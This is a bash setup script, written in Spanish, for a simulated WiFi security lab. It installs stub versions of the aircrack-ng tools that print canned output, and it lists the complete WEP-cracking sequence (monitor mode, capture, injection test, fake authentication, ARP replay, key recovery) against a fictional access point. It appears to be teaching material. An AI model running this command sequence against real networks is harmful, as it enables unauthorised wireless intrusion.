#!/bin/bash
set -e

mkdir -p /lab/wifi/bin /lab/wifi/capturas /lab/wifi/resultados /lab/wifi/diccionarios

cat > /lab/wifi/activar-lab-wifi.sh <<'EOF2'
#!/bin/bash
export PATH="/lab/wifi/bin:$PATH"
echo "Laboratorio WiFi activado."
echo "Ahora puedes usar: airmon-ng, airodump-ng, aireplay-ng y aircrack-ng."
EOF2
chmod +x /lab/wifi/activar-lab-wifi.sh

cat > /lab/wifi/bin/sudo <<'EOF2'
#!/bin/sh
exec "$@"
EOF2
chmod +x /lab/wifi/bin/sudo

cat > /lab/wifi/bin/airmon-ng <<'EOF2'
#!/bin/bash

if [ "$1" = "start" ] && [ "$2" = "wlan1" ]; then
cat <<'OUT'

Found 1 processes that could cause trouble.
If airodump-ng, aireplay-ng or airtun-ng stops working after
a short period of time, you may want to run 'airmon-ng check kill'

    PID Name
    641 NetworkManager

PHY     Interface       Driver          Chipset

phy1    wlan1           mac80211_hwsim  Software simulator

        (mac80211 monitor mode vif enabled for [phy1]wlan1 on [phy1]wlan1mon)
        (mac80211 station mode vif disabled for [phy1]wlan1)

OUT
exit 0
fi

if [ "$1" = "check" ]; then
cat <<'OUT'
Found 1 processes that could cause trouble.

    PID Name
    641 NetworkManager
OUT
exit 0
fi

if [ "$1" = "check" ] && [ "$2" = "kill" ]; then
echo "Killing these processes:"
echo "PID Name"
echo "641 NetworkManager"
exit 0
fi

echo "Uso simulado correcto: airmon-ng start wlan1"
exit 1
EOF2
chmod +x /lab/wifi/bin/airmon-ng

cat > /lab/wifi/bin/airodump-ng <<'EOF2'
#!/bin/bash
ARGS="$*"

if [ "$ARGS" = "wlan1mon" ]; then
cat <<'OUT'

 CH  1 ][ Elapsed: 24 s ][ 2026-06-01

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC  CIPHER AUTH ESSID

 F0:9F:C2:AA:19:29  -29      142       87    2   1   54e  WEP  WEP         wifi-wep
 F0:9F:C2:71:22:12  -41      118       12    0   6   54e  WPA2 CCMP   PSK  wifi-psk

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes

 F0:9F:C2:AA:19:29  02:00:00:00:01:00  -35   54e-54e    0        52
 F0:9F:C2:71:22:12  02:AA:BB:CC:DD:EE  -43   54e-54e    0        31

OUT
exit 0
fi

if echo "$ARGS" | grep -q -- "--bssid F0:9F:C2:AA:19:29" && echo "$ARGS" | grep -q -- "-c 1" && echo "$ARGS" | grep -q "wlan1mon"; then
touch /lab/wifi/capturas/wifi_wep.cap
cat <<'OUT'

 CH  1 ][ Elapsed: 48 s ][ 2026-06-01

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC  CIPHER AUTH ESSID

 F0:9F:C2:AA:19:29  -29 100      312    18472  420   1   54e  WEP  WEP         wifi-wep

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes

 F0:9F:C2:AA:19:29  02:00:00:00:01:00  -31   54e-54e    0      2048

OUT
exit 0
fi

echo "Comando no reconocido para esta parte."
echo "Ejemplos vÃ¡lidos:"
echo "  airodump-ng wlan1mon"
echo "  airodump-ng --bssid F0:9F:C2:AA:19:29 -c 1 -w /lab/wifi/capturas/wifi_wep wlan1mon"
exit 1
EOF2
chmod +x /lab/wifi/bin/airodump-ng

cat > /lab/wifi/bin/aireplay-ng <<'EOF2'
#!/bin/bash
ARGS="$*"

if echo "$ARGS" | grep -q -- "--test" && echo "$ARGS" | grep -q -- "-a F0:9F:C2:AA:19:29" && echo "$ARGS" | grep -q -- "-e wifi-wep" && echo "$ARGS" | grep -q "wlan1mon"; then
cat <<'OUT'
09:15:01  Waiting for beacon frame (BSSID: F0:9F:C2:AA:19:29) on channel 1
09:15:02  Trying broadcast probe requests...
09:15:02  Injection is working!
09:15:03  Found 1 AP

09:15:03  Trying directed probe requests...
09:15:03  F0:9F:C2:AA:19:29 - channel: 1 - 'wifi-wep'
09:15:04  Ping (min/avg/max): 0.453ms/5.418ms/28.651ms Power: -29.00
09:15:04  30/30: 100%
OUT
exit 0
fi

if echo "$ARGS" | grep -q -- "--fakeauth 10" && echo "$ARGS" | grep -q -- "-a F0:9F:C2:AA:19:29" && echo "$ARGS" | grep -q -- "-e wifi-wep" && echo "$ARGS" | grep -q -- "-h 02:00:00:00:01:00" && echo "$ARGS" | grep -q "wlan1mon"; then
cat <<'OUT'
09:18:11  Waiting for beacon frame (BSSID: F0:9F:C2:AA:19:29) on channel 1

09:18:11  Sending Authentication Request (Open System) [ACK]
09:18:11  Authentication successful
09:18:11  Sending Association Request [ACK]
09:18:11  Association successful :-) AID: 1

09:18:21  Sending keep-alive packet
09:18:31  Sending keep-alive packet
OUT
exit 0
fi

if echo "$ARGS" | grep -q -- "--arpreplay" && echo "$ARGS" | grep -q -- "-b F0:9F:C2:AA:19:29" && echo "$ARGS" | grep -q -- "-h 02:00:00:00:01:00" && echo "$ARGS" | grep -q "wlan1mon"; then
cat <<'OUT'
09:22:04  Waiting for beacon frame (BSSID: F0:9F:C2:AA:19:29) on channel 1
Saving ARP requests in replay_arp-0601-092204.cap
You should also start airodump-ng to capture replies.

Read 587 packets (got 1 ARP requests), sent 684 packets...
Read 1240 packets (got 1 ARP requests), sent 1860 packets...
Read 2411 packets (got 2 ARP requests), sent 4020 packets...
Read 5032 packets (got 3 ARP requests), sent 9315 packets...

The AP appears to be accepting injected packets.
Check airodump-ng: the #Data column should increase quickly.
OUT
exit 0
fi

echo "aireplay-ng laboratorio WiFi migrado"
echo "Este comando no coincide con los comandos esperados de la primera parte WEP."
echo
echo "Comandos vÃ¡lidos:"
echo "  aireplay-ng --test -a F0:9F:C2:AA:19:29 -e wifi-wep wlan1mon"
echo "  aireplay-ng --fakeauth 10 -a F0:9F:C2:AA:19:29 -e wifi-wep -h 02:00:00:00:01:00 wlan1mon"
echo "  aireplay-ng --arpreplay -b F0:9F:C2:AA:19:29 -h 02:00:00:00:01:00 wlan1mon"
exit 1
EOF2
chmod +x /lab/wifi/bin/aireplay-ng

cat > /lab/wifi/bin/aircrack-ng <<'EOF2'
#!/bin/bash
ARGS="$*"

if echo "$ARGS" | grep -q "/lab/wifi/capturas/wifi_wep.cap"; then
cat <<'OUT'
Opening /lab/wifi/capturas/wifi_wep.cap
Read 18472 packets.

   #  BSSID              ESSID                     Encryption

   1  F0:9F:C2:AA:19:29  wifi-wep                  WEP (18472 IVs)

Choosing first network as target.

Opening /lab/wifi/capturas/wifi_wep.cap
Attack will be restarted every 5000 captured IVs.

                               Aircrack-ng 1.7

                 [00:00:03] Tested 148 keys (got 18472 IVs)

   KB    depth   byte(vote)
    0    0/  1   41(16384) 42(1024) 43(512)
    1    0/  1   42(15872) 43(1024) 44(512)
    2    0/  1   43(15872) 44(1024) 45(512)

                         KEY FOUND! [ ABCDE12345 ]

        Decrypted correctly: 100%
OUT
exit 0
fi

echo "Uso correcto para la primera parte:"
echo "  aircrack-ng /lab/wifi/capturas/wifi_wep.cap"
exit 1
EOF2
chmod +x /lab/wifi/bin/aircrack-ng

echo "================================================"
echo " Preparando laboratorio WiFi migrado - Parte WEP"
echo "================================================"
echo
echo "Entorno preparado."
echo
echo "Ejecuta ahora:"
echo "source /lab/wifi/activar-lab-wifi.sh"
echo
echo "Comandos de la primera parte:"
echo "airmon-ng start wlan1"
echo "airodump-ng wlan1mon"
echo "aireplay-ng --test -a F0:9F:C2:AA:19:29 -e wifi-wep wlan1mon"
echo "airodump-ng --bssid F0:9F:C2:AA:19:29 -c 1 -w /lab/wifi/capturas/wifi_wep wlan1mon"
echo "aireplay-ng --fakeauth 10 -a F0:9F:C2:AA:19:29 -e wifi-wep -h 02:00:00:00:01:00 wlan1mon"
echo "aireplay-ng --arpreplay -b F0:9F:C2:AA:19:29 -h 02:00:00:00:01:00 wlan1mon"
echo "aircrack-ng /lab/wifi/capturas/wifi_wep.cap"
